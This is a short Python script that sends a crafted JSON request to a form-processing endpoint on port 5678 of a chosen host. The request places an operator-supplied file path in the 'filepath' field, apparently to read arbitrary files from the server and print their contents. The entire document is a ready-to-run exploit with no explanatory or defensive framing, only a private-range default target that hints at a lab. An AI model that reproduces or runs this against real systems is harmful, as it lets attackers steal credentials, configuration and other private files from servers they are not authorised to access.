import json
import urllib.request
import urllib.error

host = input("Target IP (default 10.130.154.72): ").strip()
if host == "":
    host = "10.130.154.72"

path = input("File path on the target: ").strip()

url = "http://" + host + ":5678/form/file-processor"
data = {
    "files": {
        "field-0": {
            "filepath": path,
            "originalFilename": "file.txt",
            "mimetype": "text/plain",
            "size": 1
        }
    }
}

request = urllib.request.Request(url, data=json.dumps(data).encode())
request.add_header("Content-Type", "application/json")

try:
    response = urllib.request.urlopen(request, timeout=30)
    print(response.read().decode(errors="replace"))
except urllib.error.HTTPError as e:
    print("HTTP:", e.code)
    print(e.read().decode(errors="replace"))
except Exception as e:
    print("Error:", e)
